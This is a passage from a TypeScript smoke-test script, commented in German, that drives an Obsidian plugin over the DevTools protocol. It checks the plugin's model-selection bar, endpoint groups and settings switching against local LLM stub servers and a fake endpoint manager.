        const p = app.plugins.plugins[${q(PLUGIN_ID)}];
        p.settings.endpoints = JSON.parse(${q(vorherN)});
        await p.saveSettings();
        p.llm.invalidate();
        return { ok: true };
      `).catch(() => null);
    }
    await stubN.stop();
  }
}

/** ML1–ML5: die Modellzeile (Kit `model-bar`) im Panel, am echten DOM gegen einen Stub mit zwei Modellen. Seit dem Kit-Rahmen (Welle 37) baut der Rahmen
 *  die Zeile; ML5 belegt mit Marken an Auftragsfeld und Bedienteilen, was ein Modell- und ein Quellenwechsel neu zeichnen (dasselbe Element = kein Neuaufbau). */
async function pruefeModellzeile(cdp: Cdp): Promise<void> {
  console.log("\nML · Modellzeile (Kit model-bar)");
  const [N1, N2, N3, N4, N5, N7] = [
    "ML1 Modellzeile: eine Zeile im Panel, das Dropdown traegt „Automatisch“ und BEIDE Modelle, hat einen Namen, Neu laden sagt die Zahl an",
    "ML2 Modellzeile: der Wechsel wirkt, die naechste Anfrage am Endpunkt traegt das gewaehlte Modell",
    "ML3 Modellzeile: die Denk-Steuerung steht IN der Zeile, nicht in der Lauf-Zeile",
    "ML4 Modellzeile: waehrend eines Laufs gesperrt, danach wieder frei",
    "ML5 Modellzeile: Modellwechsel und Quellenwechsel zeichnen die Bedienteile neu, das Auftragsfeld bleibt dasselbe samt Text, der Quelltext bleibt",
    "ML7 Modellzeile im Seitenleisten-Panel (unter 340 px Zeilenbreite): die Denkstufe ist auf ihr Zeichen gefaltet und der Modellname bleibt lesbar (Kit 0.77.1)",
  ] as const;
  const A = "smoke-zeile-a", B = "smoke-zeile-b";
  const stub = await startLlmStub({ models: [A, B], takt: STUB_TAKT_MS, nachlaufMs: 3 * STUB_TAKT_MS, standard: { text: "ok", model: A } });
  let vorher: { eps: unknown } | null = null;
  const lies = (): Promise<{ zeilen: number; optionen: string[]; ansage: string; label: string | null; gesperrt: boolean; neuLaden: boolean; wert: string }> => cdp.evaluate(`
    const z = [...document.querySelectorAll(".okit-model-bar")];
    const sel = z[0] ? z[0].querySelector("select") : null;
    const neu = z[0] ? z[0].querySelector(".okit-model-bar-refresh") : null;
    return {
      zeilen: z.length, optionen: sel ? [...sel.options].map((o) => o.textContent) : [],
      ansage: z[0] && z[0].querySelector(".okit-model-bar-status") ? z[0].querySelector(".okit-model-bar-status").textContent : "",
      label: sel ? sel.getAttribute("aria-label") : null, gesperrt: !!(sel && sel.disabled), neuLaden: !!(neu && neu.disabled), wert: sel ? sel.value : "",
    };
  `);
  try {
    vorher = await cdp.evaluate<{ eps: unknown }>(`return { eps: app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints };`);
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(stub.url)}, model: ${q(A)} }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      app.commands.executeCommandById(${q(`${PLUGIN_ID}:open-panel`)});
      await new Promise((r) => setTimeout(r, 500));
      return { ok: true };
    `);
    await waehleQuelle(cdp, 2);
    await cdp.evaluate(`
      const el = document.querySelector(".lt-freetext");
      el.value = "Could you maybe send the report by Friday?";
      el.dispatchEvent(new Event("input", { bubbles: true }));
      return { ok: true };
    `);
    await setzeNotiz(cdp, "Keep it short.");

    // ML1
    await clickReal(cdp, `document.querySelector(".okit-model-bar-refresh")`);
    await pollUntil<string>(cdp, `const z = document.querySelector(".okit-model-bar-status"); return z && /^2 (models? loaded|Modelle? geladen)/.test(z.textContent.trim()) ? z.textContent : null;`, 5000, 150);
    const z1 = await lies();
    const modelle = (o: string[]): number => o.filter((x) => x.startsWith("smoke-zeile-")).length;
    record(N1, z1.zeilen === 1 && modelle(z1.optionen) === 2 && z1.optionen.some((o) => /^(Automatic|Automatisch)/.test(o)) && !!z1.label && /^2 (models? loaded|Modelle? geladen)/.test(z1.ansage.trim()),
      `${z1.zeilen} Zeile, Eintraege ${JSON.stringify(z1.optionen)}, Name „${z1.label ?? ""}“, Ansage „${z1.ansage.trim()}“`);

    // ML2 — Wahl B, dann ein Lauf; der Stub schneidet den Body mit.
    await cdp.evaluate(`
      const sel = document.querySelector(".okit-model-bar select");
      sel.value = ${q(B)};
      sel.dispatchEvent(new Event("change", { bubbles: true }));
      return { ok: true };
    `);
    const inUse = await pollUntil<string>(cdp, `const p = app.plugins.plugins[${q(PLUGIN_ID)}]; return p.llm.modelInUse() === ${q(B)} ? p.llm.modelInUse() : null;`, 5000, 150);
    const lauf = await laufeTune(cdp);
    const gesendet = stub.anfragen().filter((a) => a.route === "chat").map((a) => (a.json as { model?: string } | undefined)?.model);
    record(N2, !!inUse && lauf && gesendet.at(-1) === B,
      `modelInUse ${inUse ? `„${inUse}“` : "nicht gewechselt"}, Lauf ${lauf ? "ok" : "fehlgeschlagen"}, Anfrage am Stub trug „${String(gesendet.at(-1))}“ (erwartet „${B}“; Gegenprobe: Zeilen-Modell war „${A}“)`);

    // ML3
    const d = await cdp.evaluate<{ inZeile: number; gesamt: number; inLauf: number }>(`
      return {
        inZeile: document.querySelectorAll(".okit-model-bar .okit-thinking-control").length,
        gesamt: document.querySelectorAll(".okit-thinking-control").length,
        inLauf: document.querySelectorAll(".okit-prompt-panel-actions .okit-thinking-control").length,
      };
    `);
    record(N3, d.inZeile === 1 && d.gesamt === 1 && d.inLauf === 0, `Denk-Steuerung in der Zeile ${d.inZeile}, im Panel insgesamt ${d.gesamt}, in der Lauf-Zeile (Gegenprobe, soll 0) ${d.inLauf}`);

    // ML4 — Sperre im Lauf (verlangsamter Stub)
    let waehrend: Awaited<ReturnType<typeof lies>> | null = null;
    const davor = await lies();
    const ok4 = await laufeTune(cdp, async () => { waehrend = await lies(); });
    const danach = await lies();
    const w = waehrend as Awaited<ReturnType<typeof lies>> | null;
    record(N4, ok4 && !davor.gesperrt && !davor.neuLaden && !!w && w.gesperrt && w.neuLaden && !danach.gesperrt && !danach.neuLaden,
      `gesperrt (Dropdown/Neu laden): davor ${davor.gesperrt}/${davor.neuLaden} (Gegenprobe: frei), waehrend ${w ? `${w.gesperrt}/${w.neuLaden}` : "nicht gemessen"}, danach ${danach.gesperrt}/${danach.neuLaden}`);

    // ML5 — Marken an Auftragsfeld (Rahmen) und Bedienteilen (Station 3). Ein Modellwechsel zeichnet die Bedienteile neu (Kit: kontextabhaengige Hinweise folgen dem Modell), ein Quellenwechsel ebenso;
    // das Auftragsfeld ersetzt der Rahmen nie, und die getippten Texte bleiben (Garantie „Eingaben gehen nie verloren“).
    // Erst auf Ruhe warten: eine noch ausstehende, entprellte Mitschrift der Auswahl (`selectionchange` ruft `refreshControls`) zeichnet die Bedienteile neu und
    // zaehlte sonst als Folge des Modellwechsels (ML5 wackelte, Welle 40). Ruhe heisst: dieselben Bedienteile ueber 500 ms.
    await cdp.evaluate(`
      for (let i = 1; i <= 20; i++) {
        const teile = document.querySelector(".lt-controls");
        if (teile) teile.__ruhe = i;
        await new Promise((r) => setTimeout(r, 500));
        if (document.querySelector(".lt-controls")?.__ruhe === i) break;
      }
      return { ok: true };
    `);
    const marke = `document.querySelector(".okit-prompt-panel-input").__w37 = 1; document.querySelector(".lt-controls").__w37 = 1; return { ok: true };`;
    const marken = `return { feld: document.querySelector(".okit-prompt-panel-input")?.__w37 === 1, teile: document.querySelector(".lt-controls")?.__w37 === 1, anzahl: document.querySelectorAll(".lt-controls").length, auftrag: document.querySelector(".okit-prompt-panel-input")?.value ?? null, quelltext: document.querySelector(".lt-freetext")?.value ?? null, wert: document.querySelector(".okit-model-bar select").value };`;
    type Marken = { feld: boolean; teile: boolean; anzahl: number; auftrag: string | null; quelltext: string | null; wert: string };
    await cdp.evaluate(marke);
    const vorModell = await cdp.evaluate<Marken>(marken);
    await cdp.evaluate(`
      const sel = document.querySelector(".okit-model-bar select");
      sel.value = ${q(A)};
      sel.dispatchEvent(new Event("change", { bubbles: true }));
      return { ok: true };
    `);
    await pollUntil<{ ok: boolean }>(cdp, `return document.querySelector(".lt-controls")?.__w37 === 1 ? null : { ok: true };`, 5000, 150);
    const nachModell = await cdp.evaluate<Marken>(marken);
    await cdp.evaluate(marke);
    await waehleQuelle(cdp, 1);
    const nachQuelle = await cdp.evaluate<Marken>(marken);
    record(N5, vorModell.wert !== A && !!vorModell.auftrag && !!vorModell.quelltext
      && nachModell.wert === A && nachModell.feld && !nachModell.teile && nachModell.anzahl === 1 && nachModell.auftrag === vorModell.auftrag && nachModell.quelltext === vorModell.quelltext
      && nachQuelle.feld && !nachQuelle.teile && nachQuelle.auftrag === vorModell.auftrag,
      `Dropdown „${vorModell.wert}“ → „${nachModell.wert}“; nach dem Modellwechsel: Auftragsfeld ${nachModell.feld ? "dasselbe" : "ERSETZT"}, Auftrag „${nachModell.auftrag ?? "fehlt"}“, Quelltext „${nachModell.quelltext ?? "fehlt"}“ (vorher „${vorModell.auftrag ?? "fehlt"}“ / „${vorModell.quelltext ?? "fehlt"}“), Bedienteile ${nachModell.teile ? "NICHT neu gezeichnet" : "neu gezeichnet"} (${nachModell.anzahl}×); nach dem Quellenwechsel: Auftragsfeld ${nachQuelle.feld ? "dasselbe" : "ERSETZT"}, Bedienteile ${nachQuelle.teile ? "NICHT neu gezeichnet" : "neu gezeichnet"}`);

    // ML7 — die Seitenleiste auf 300 px (Panel 277 bis 328 px breit): unter 340 px Zeilenbreite faltet die Denkstufe auf ihr Zeichen (Kit 0.77.1, vorher 260), der Modellname behaelt den Platz.
    // Lesbar heisst: der ganze gewaehlte Name passt in den Text-Platz des Dropdowns (Canvas-Breite gegen Innenbreite); Gegenprobe ist der Pin 0.76.1 (Schwelle 260): dort bleibt die Stufenwahl breit.
    // Die Stufenwahl steht nur da, wenn die Verbindung ein Backend meldet (die Modelle A und B der Punkte davor haben keines): ML7 stellt den Endpunkt auf einen eigenen Stub mit LM-Studio-Pfad (wie ML6) und einem Qwen3-Namen,
    // Zeichnen wie in ML6 (resolve, dann refresh), und der ganze Block laeuft im selben Versuch, damit der Stub und die Seitenleiste in jedem Fall wieder abgebaut werden.
    const M7 = "qwen3-8b";
    const stub7 = await startLlmStub({ models: [M7], kontext: { geladen: 4096 }, standard: { text: "ok", model: M7 } });
    const breite0 = await cdp.evaluate<number>(`return app.workspace.rightSplit.size ?? 300;`);
    try {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${q(PLUGIN_ID)}];
        p.settings.endpoints = [{ url: ${q(stub7.url)}, model: ${q(M7)} }];
        await p.saveSettings();
        p.llm.invalidate();
        await p.llm.resolve();
        const leaf = app.workspace.getLeavesOfType(${q(VIEW_TYPE)})[0];
        if (leaf && leaf.view && leaf.view.refresh) leaf.view.refresh();
        for (let i = 0; i < 30 && !document.querySelector(".okit-model-bar .okit-thinking-control select"); i++) await new Promise((r) => setTimeout(r, 150));
        return { ok: true };
      `);
      await cdp.evaluate(`app.workspace.rightSplit.setSize(300); await new Promise((r) => setTimeout(r, 600)); return { ok: true };`);
      const m7 = await cdp.evaluate<{ zeile: number; stufe: number; modell: number; name: string; textBreite: number; platz: number; zeichen: number; gesamt: number } | null>(`
        const bar = document.querySelector(".okit-model-bar"); const ms = bar && bar.querySelector(".okit-model-bar-select, select"); const ts = bar && bar.querySelector(".okit-thinking-control select");
        if (!bar || !ms || !ts) return null;
        const cs = getComputedStyle(ms); const name = ms.options[ms.selectedIndex].textContent;
        const c = document.createElement("canvas").getContext("2d"); c.font = cs.fontWeight + " " + cs.fontSize + " " + cs.fontFamily;
        const platz = ms.getBoundingClientRect().width - parseFloat(cs.paddingLeft) - parseFloat(cs.paddingRight);
        let zeichen = 0; while (zeichen < name.length && c.measureText(name.slice(0, zeichen + 1)).width <= platz) zeichen++;
        return { zeile: Math.round(bar.getBoundingClientRect().width), stufe: Math.round(ts.getBoundingClientRect().width), modell: Math.round(ms.getBoundingClientRect().width), name, textBreite: Math.round(c.measureText(name).width), platz: Math.round(platz), zeichen, gesamt: name.length };
      `);
      if (!m7) {
        const diag = await cdp.evaluate<string>(`const bar = document.querySelector(".okit-model-bar"); const tc = document.querySelector(".okit-thinking-control"); return JSON.stringify({ zeilen: document.querySelectorAll(".okit-model-bar").length, selects: bar ? bar.querySelectorAll("select").length : -1, steuerung: tc ? tc.outerHTML.slice(0, 160) : null, modell: bar && bar.querySelector("select") ? bar.querySelector("select").value : null, aktiv: app.plugins.plugins[${q(PLUGIN_ID)}].llm.modelInUse() });`).catch(() => "Diagnose fehlgeschlagen");
        nichtGemessen(N7, `keine Modellzeile, kein Modell-Dropdown oder keine Denk-Steuerung im Panel (${diag})`);
      }
      else if (m7.zeile >= 340) nichtGemessen(N7, `die Zeile ist ${m7.zeile} px breit (Seitenleiste 300 px gesetzt): die Faltschwelle (340 px) ist nicht unterschritten, nichts zu messen`);
      else record(N7, m7.stufe <= 80 && m7.zeichen === m7.gesamt,
        `Zeile ${m7.zeile} px · Stufenwahl ${m7.stufe} px (gefaltet: bis 80 px verlangt) · Modell-Dropdown ${m7.modell} px, Name „${m7.name}“ ${m7.textBreite} px bei ${m7.platz} px Platz: ${m7.zeichen} von ${m7.gesamt} Zeichen lesbar`);
    } finally {
      await cdp.evaluate(`app.workspace.rightSplit.setSize(${Number(breite0)}); return { ok: true };`).catch(() => null);
      await stub7.stop();
    }
  } catch (e) {
    for (const n of [N1, N2, N3, N4, N5, N7]) if (!aufgezeichnet(n)) nichtGemessen(n, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      if (!p) return { ok: false };
      p.settings.endpoints = ${JSON.stringify(vorher?.eps ?? [])};
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      return { ok: true };
    `).catch(() => null);
    await stub.stop();
  }
}

/** GR1–GR3: Modellzeile mit Gruppen je Endpunkt am echten Fenster (obsidian-kit 0.89.0, Welle 34). Im Staging-Vault gibt es keinen echten Endpoint Manager; der zentrale Fake (`installFakeManager`) traegt drei
 *  Endpunkte (`lm`, `zwei`, `aus` unerreichbar), `fakeManagerAendere` aendert ihn und meldet „changed“. Gegenproben im Punkt: GR1 misst die flache Liste VOR dem Manager, GR2 den Zustand VOR dem Abschalten,
 *  GR3 die Zahl der Hoerer. Das Plugin selbst haengt am Manager (`main.ts`: `onEndpointManagerChanged` → `panel().refresh()` + `reloadModels()`, ein Voll-Draw baut die Zeile neu): GR3 sperrt beide Aufrufe
 *  fuer die Dauer der Messung (Zaehler ohne Durchruf); zeichnet die Zeile trotzdem neu, hat sie sich selbst abonniert (Kit 0.87.0). */
/** `--mutation endpoints|abo`: Gegenprobe des Treibers fuer GR1–GR3 (siehe pruefeGruppen). */
let MUTATION_GR: string | undefined;
interface ZeileGr { alle: string[]; gruppen: Array<{ label: string; optionen: Array<{ text: string; disabled: boolean; wert: string }> }>; erste: string; wert: string; text: string; warn: boolean; warnText: string }
const LIES_GR = (bedingung: string): string => `
  const s = document.querySelector(".okit-model-bar-select");
  if (!s) return null;
  const w = document.querySelector(".okit-model-bar-warn");
  const z = { alle: [...s.options].map((o) => o.textContent ?? ""),
    gruppen: [...s.querySelectorAll("optgroup")].map((g) => ({ label: g.label, optionen: [...g.querySelectorAll("option")].map((o) => ({ text: o.textContent ?? "", disabled: o.disabled, wert: o.value })) })),
    erste: s.options[0] ? s.options[0].textContent ?? "" : "", wert: s.value, text: s.selectedOptions[0] ? s.selectedOptions[0].textContent ?? "" : "",
    warn: !!w && !w.classList.contains("is-hidden"), warnText: w ? (w.getAttribute("aria-label") ?? "") : "" };
  return (${bedingung}) ? z : null;`;

async function pruefeGruppen(cdp: Cdp): Promise<void> {
  console.log("\nGR · Modellzeile mit Gruppen je Endpunkt (Fake-Manager)");
  const [N1, N2, N3] = [
    "GR1 Modellzeile mit Gruppen (obsidian-kit 0.89.0, Fake-Manager mit drei Endpunkten): ohne Manager keine Gruppe, mit Manager eine Gruppe je Endpunkt (der unerreichbare mit gesperrtem Hinweis), die Wahl unter dem zweiten Endpunkt bindet Endpunkt UND Modell",
    "GR2 Verwaiste Wahl: schaltet der Manager den gewaehlten Endpunkt ab, zeigt die Zeile den Grund mit Warnzeichen (strictChoice: keiner springt ein), die gespeicherte Wahl bleibt in der data.json und gilt wieder, sobald der Endpunkt zurueck ist",
    "GR3 Selbst-Abo: meldet der Manager eine Aenderung (Endpunkt entfernt), zeichnet die Zeile neu, auch wenn das Plugin Panel-Neuzeichnung und Modell-Neuladen nicht ausfuehrt",
  ] as const;
  const PLG = `app.plugins.plugins[${q(PLUGIN_ID)}]`;
  const stub = await startLlmStub({ models: ["qwen-smoke"], standard: { text: "ok", model: "qwen-smoke" } });
  let vorher: { eps: unknown; choice: unknown } | null = null;
  const warte = (bedingung: string, ms = 15_000): Promise<ZeileGr | null> => pollUntil<ZeileGr>(cdp, LIES_GR(bedingung), ms, 250).catch(() => null);
  const oeffnePanel = async (): Promise<void> => {
    await cdp.evaluate(`app.workspace.detachLeavesOfType(${q(VIEW_TYPE)}); await new Promise((r) => setTimeout(r, 300)); app.commands.executeCommandById(${q(`${PLUGIN_ID}:open-panel`)}); await new Promise((r) => setTimeout(r, 500)); return { ok: true };`);
  };
  const gespeicherteWahl = (): Promise<unknown> => cdp.evaluate<unknown>(`
    try { return JSON.parse(await app.vault.adapter.read(app.vault.configDir + "/plugins/" + ${q(PLUGIN_ID)} + "/data.json")).choice ?? null; } catch { return "unlesbar"; }`);
  const neuAufloesen = (): Promise<unknown> => cdp.evaluate(`const p = ${PLG}; p.llm.invalidate(); await p.llm.resolve(); return { ok: true };`);
  try {
    vorher = await cdp.evaluate<{ eps: unknown; choice: unknown }>(`const p = ${PLG}; return { eps: p.settings.endpoints, choice: p.settings.choice };`);
    // Ohne Manager: die flache Liste (Gegenprobe zu GR1).
    await cdp.evaluate(`const p = ${PLG}; p.settings.endpoints = [{ url: ${q(stub.url)}, model: "qwen-smoke" }]; p.settings.choice = {}; await p.saveSettings(); p.llm.invalidate(); await p.llm.resolve(); return { ok: true };`);
    await oeffnePanel();
    const flach = await warte(`z.alle.length >= 1`);
    if (flach === null) { for (const n of [N1, N2, N3]) nichtGemessen(n, "die Modellzeile ist ohne Manager nicht erschienen (kein .okit-model-bar-select im Panel)"); return; }
    const ep = (id: string, models: string[], extra: Record<string, unknown> = {}) => ({ id, label: `Smoke ${id}`, url: stub.url, models, ...extra });
    const inst = await installZentralFakeManager(cdp, { pluginId: MANAGER_PLUGIN_ID, endpunkte: [ep("lm", ["qwen-smoke", "lm-zwei"]), ep("zwei", ["z-eins", "z-zwei"]), ep("aus", ["aus-std"], { unerreichbar: true })], invalidiere: [PLUGIN_ID] });
    if (!inst.installiert) throw new Error(`Fake-Manager nicht eingebaut: ${inst.grund ?? "?"}`);
    await cdp.evaluate(`const p = ${PLG}; p.settings.choice = {}; await p.saveSettings(); p.llm.invalidate(); await p.llm.resolve(); return { ok: true };`);
    // Gegenprobe des Treibers (`--mutation endpoints|abo`): macht die Modellzeile blind, damit der Punkt rot werden MUSS. `endpoints`: die Verbindung kennt keine Endpunkte (flache Liste), `abo`: weder Verbindung
    // noch Manager melden der Zeile etwas. Ohne den Schalter bleibt alles unberuehrt.
    if (MUTATION_GR === "endpoints") await cdp.evaluate(`const l = ${PLG}.llm; window.__ltMut = { e: l.endpoints }; l.endpoints = () => []; return { ok: true };`);
    if (MUTATION_GR === "abo") await cdp.evaluate(`const l = ${PLG}.llm; const a = app.plugins.plugins[${q(MANAGER_PLUGIN_ID)}].api; window.__ltMut = { s: l.subscribe, o: a.on }; l.subscribe = () => () => {}; a.on = () => () => {}; return { ok: true };`);
    await oeffnePanel();

    // GR1
    const z = await warte(`z.gruppen.length === 3 && z.gruppen.every((g) => g.optionen.length > 0) && !z.gruppen.some((g) => g.optionen.some((o) => /loading|laedt|lädt/i.test(o.text)))`);
    if (z === null) {
      // Der Fake steht nachweislich im Slot (list liefert drei Chat-Endpunkte): zeigt die Zeile trotzdem keine Gruppen, ist das ein Befund am Plugin (rot), nicht „nichts gemessen“.
      const jetzt = await cdp.evaluate<{ endpunkte: number; optionen: string[] }>(`const a = app.plugins.plugins[${q(MANAGER_PLUGIN_ID)}]?.api; const s = document.querySelector(".okit-model-bar-select"); return { endpunkte: a ? a.list({ capability: "chat" }).length : -1, optionen: s ? [...s.options].map((o) => o.textContent ?? "") : [] };`);
      if (jetzt.endpunkte !== 3) nichtGemessen(N1, `der Fake-Manager liefert ${jetzt.endpunkte} statt 3 Chat-Endpunkte: die Ausgangslage fehlt`);
      else record(N1, false, `der Manager liefert 3 Endpunkte, die Zeile zeigte nach 15 s keine drei fertigen Gruppen · Optionen ${JSON.stringify(jetzt.optionen)}`);
    }
    else {
      const gr = (label: string) => z.gruppen.find((g) => g.label === label);
      const lm = gr("Smoke lm"), zwei = gr("Smoke zwei"), aus = gr("Smoke aus");
      const texte = (g?: { optionen: Array<{ text: string }> }) => (g ? g.optionen.map((o) => o.text).join("|") : "");
      const gruppenOk = !!lm && !!zwei && !!aus && texte(lm) === "Default (qwen-smoke)|qwen-smoke|lm-zwei" && texte(zwei) === "Default (z-eins)|z-eins|z-zwei"
        && aus.optionen.some((o) => o.disabled && o.wert === "" && /not reachable|nicht erreichbar/i.test(o.text));
      const waehle = await cdp.evaluate<boolean>(`
        const s = document.querySelector(".okit-model-bar-select");
        const o = [...s.querySelectorAll("optgroup")].filter((g) => g.label === "Smoke zwei").flatMap((g) => [...g.querySelectorAll("option")]).find((x) => x.textContent === "z-zwei");
        if (!o) return false;
        s.value = o.value; s.dispatchEvent(new Event("change", { bubbles: true })); return true;`);
      const nach = await pollUntil<{ text: string }>(cdp, `
        const w = ${PLG}.settings.choice; const s = document.querySelector(".okit-model-bar-select");
        return w && w.endpointId === "zwei" && w.model === "z-zwei" ? { text: s.selectedOptions[0] ? s.selectedOptions[0].textContent : "" } : null;`, 10_000, 250).catch(() => null);
      const gespeichert = await gespeicherteWahl();
      record(N1, gruppenOk && waehle && nach !== null && nach.text === "z-zwei" && JSON.stringify(gespeichert) === JSON.stringify({ endpointId: "zwei", model: "z-zwei" }) && flach.gruppen.length === 0 && /Automatic|Automatisch/i.test(z.erste),
        `ohne Manager ${flach.gruppen.length} Gruppen (Optionen ${JSON.stringify(flach.alle)}) · mit Manager ${z.gruppen.map((g) => `${g.label}[${g.optionen.map((o) => o.text + (o.disabled ? " (gesperrt)" : "")).join(", ")}]`).join(" · ")} · erste Option „${z.erste}“ · nach der Wahl: gewaehlt ${waehle ? "ja" : "NEIN"}, gezeigt „${nach?.text ?? "?"}“, data.json ${JSON.stringify(gespeichert)}`);
    }

    // GR2
    const vorWaise = await warte(`z.text === "z-zwei"`, 5000);
    if (vorWaise === null) nichtGemessen(N2, "die Wahl z-zwei war vor dem Abschalten nicht gezeigt (GR1 hat sie nicht gesetzt): die Ausgangslage fehlt");
    else {
      const a1 = await fakeManagerAendere(cdp, { enabled: { zwei: false } });
      if ("fehler" in a1) throw new Error(a1.fehler);
      await neuAufloesen();
      // strictChoice: keiner springt ein. Die Zeile haelt die Wahl als gewaehlten Eintrag, dessen Text der Grund ist.
      const w = await warte(`z.warn && z.wert !== "" && /zwei.*(switched off|abgeschaltet)/i.test(z.text)`, 10_000);
      const waehrend = await gespeicherteWahl();
      // Ohne den Ist-Stand der Zeile und der Verbindung ist ein rotes GR2 nicht zuzuordnen.
      const ist = await cdp.evaluate<{ wert?: string; text?: string; optionen: string[]; warn: boolean; kind: string | null; grund: string | null; verbunden: boolean; aktiv: string | null }>(`const p = ${PLG}; const s = document.querySelector(".okit-model-bar-select"); const w = document.querySelector(".okit-model-bar-warn"); const src = p.llm.source(); return { wert: s?.value, text: s?.selectedOptions[0]?.textContent, optionen: s ? [...s.options].map((o) => o.textContent) : [], warn: !!w && !w.classList.contains("is-hidden"), kind: src.kind ?? null, grund: src.reason ?? null, verbunden: !!src.config, aktiv: p.llm.activeEndpointId() ?? null };`);
      await fakeManagerAendere(cdp, { enabled: { zwei: true } });
      await neuAufloesen();
      const zurueck = await warte(`z.text === "z-zwei" && !z.warn`, 10_000);
      if (w === null) record(N2, false, `nach dem Abschalten von „zwei“ zeigte die Zeile nicht den Grund mit Warnzeichen (vorher gezeigt „${vorWaise.text}“, Warnzeichen ${String(vorWaise.warn)}) · data.json ${JSON.stringify(waehrend)} · IST ${JSON.stringify(ist)}`);
      else record(N2, !vorWaise.warn && !ist.verbunden && /switched off|abgeschaltet/i.test(w.warnText) && /zwei/.test(w.warnText) && JSON.stringify(waehrend) === JSON.stringify({ endpointId: "zwei", model: "z-zwei" }) && zurueck !== null,
        `vorher „${vorWaise.text}“ ohne Warnzeichen · abgeschaltet: gezeigt „${w.text}“, Warnzeichen „${w.warnText}“, Verbindung ${ist.verbunden ? `SPRANG EIN (${ist.aktiv ?? "?"})` : `ohne Endpunkt (${ist.grund ?? "?"})`}, data.json ${JSON.stringify(waehrend)} · wieder an: ${zurueck === null ? "Wahl NICHT zurueck" : `gezeigt „${zurueck.text}“, ohne Warnzeichen`}`);
    }

    // GR3
    const vor = await warte(`z.gruppen.length === 3`, 5000);
    if (vor === null) nichtGemessen(N3, "vor der Aenderung standen nicht drei Gruppen: die Ausgangslage fehlt");
    else {
      await cdp.evaluate(`
        const v = app.workspace.getLeavesOfType(${q(VIEW_TYPE)})[0].view;
        window.__ltGr3 = { refresh: v.refresh, reload: v.reloadModels, n: 0, view: v, select: document.querySelector(".okit-model-bar-select") };
        v.refresh = function () { window.__ltGr3.n += 1; }; v.reloadModels = function () { window.__ltGr3.n += 1; };
        return { ok: true };`);
      const a2 = await fakeManagerAendere(cdp, { entferne: ["aus"] });
      if ("fehler" in a2) throw new Error(a2.fehler);
      const nach = await warte(`z.gruppen.length === 2 && !z.gruppen.some((g) => g.label === "Smoke aus")`, 8000);
      const host = await cdp.evaluate<{ gesperrt: number; gleich: boolean }>(`
        const g = window.__ltGr3; const r = { gesperrt: g.n, gleich: document.querySelector(".okit-model-bar-select") === g.select };
        g.view.refresh = g.refresh; g.view.reloadModels = g.reload; delete window.__ltGr3; return r;`);
      record(N3, a2.hoerer >= 1 && a2.gemeldet >= 1 && nach !== null && host.gleich,
        `Hoerer am Manager ${a2.hoerer}, gemeldet ${a2.gemeldet} · Gruppen vorher ${vor.gruppen.length}, nachher ${nach === null ? "unveraendert/anders" : String(nach.gruppen.length)} (soll 2, ohne „Smoke aus“) · refresh()/reloadModels() des Plugins ${host.gesperrt}-mal gerufen (gesperrt, ohne Durchruf; sie sind nicht der Grund der Neuzeichnung) · dieselbe Zeile (select) ${String(host.gleich)}`);
    }
  } catch (e) {
    for (const n of [N1, N2, N3]) if (!aufgezeichnet(n)) nichtGemessen(n, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    await cdp.evaluate(`
      const p = ${PLG}; if (!p) return { ok: false };
      const g = window.__ltGr3; if (g) { g.view.refresh = g.refresh; g.view.reloadModels = g.reload; delete window.__ltGr3; }
      const m = window.__ltMut; if (m) { if (m.e) p.llm.endpoints = m.e; if (m.s) p.llm.subscribe = m.s; delete window.__ltMut; }
      p.settings.endpoints = ${JSON.stringify(vorher?.eps ?? [])}; p.settings.choice = ${JSON.stringify(vorher?.choice ?? {})}; await p.saveSettings(); return { ok: true };`).catch(() => undefined);
    await entferneFakeManager(cdp, { pluginId: MANAGER_PLUGIN_ID, invalidiere: [PLUGIN_ID] }).catch(() => undefined);
    await cdp.evaluate(`const p = ${PLG}; if (p) { p.llm.invalidate(); await p.llm.resolve().catch(() => undefined); } return { ok: true };`).catch(() => undefined);
    await stub.stop();
  }
}

/** ML6 — der echte Wechsel (Task „Denk-Steuerung der Modellzeile fuellt sich erst nach refresh()“, Welle 29/30): Endpunkt IN DEN EINSTELLUNGEN umstellen (Adressfeld der ersten
 *  Zeile, Commit bei blur wie fuer einen Nutzer), Panel offen lassen, Einstellungen schliessen, und die Stufenwahl der Modellzeile muss ohne `view.refresh()` da sein.
 *  Vorbedingung (sonst „nichts gemessen“): vor dem Wechsel steht KEINE Stufenwahl da (Stub A ohne LM-Studio-Pfad, Modell ohne erkannte Familie → keine Stufen) und nach dem Wechsel
 *  meldet die Verbindung `lmstudio` (Stub B mit `/api/v0/models`). Gegenprobe im selben Punkt: nach einem `refresh()` steht die Stufenwahl (die Zeile KANN sie zeigen). */
async function pruefeWechsel(cdp: Cdp, port: number): Promise<void> {
  const NAME = "ML6 Endpunktwechsel in den Einstellungen: die Stufenwahl der Modellzeile erscheint im offenen Panel ohne weitere Handlung (kein refresh())";
  const MODELL = "smoke-wechsel";
  const stubA = await startLlmStub({ models: [MODELL], standard: { text: "ok", model: MODELL } });
  const stubB = await startLlmStub({ models: [MODELL], kontext: { geladen: 4096 }, standard: { text: "ok", model: MODELL } });
  let vorher: { eps: unknown } | null = null;
  let stelle: SettingsStelle | null = null;
  const stufenwahl = (): Promise<number> => cdp.evaluate<number>(`return document.querySelectorAll(".okit-model-bar .okit-thinking-control select").length;`);
  try {
    vorher = await cdp.evaluate<{ eps: unknown }>(`return { eps: app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints };`);
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(stubA.url)}, model: ${q(MODELL)} }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      app.commands.executeCommandById(${q(`${PLUGIN_ID}:open-panel`)});
      await new Promise((r) => setTimeout(r, 800));
      const leaf = app.workspace.getLeavesOfType(${q(VIEW_TYPE)})[0];
      if (leaf && leaf.view && leaf.view.refresh) leaf.view.refresh();
      await new Promise((r) => setTimeout(r, 500));
      return { ok: true };
    `);
    const davor = await stufenwahl();
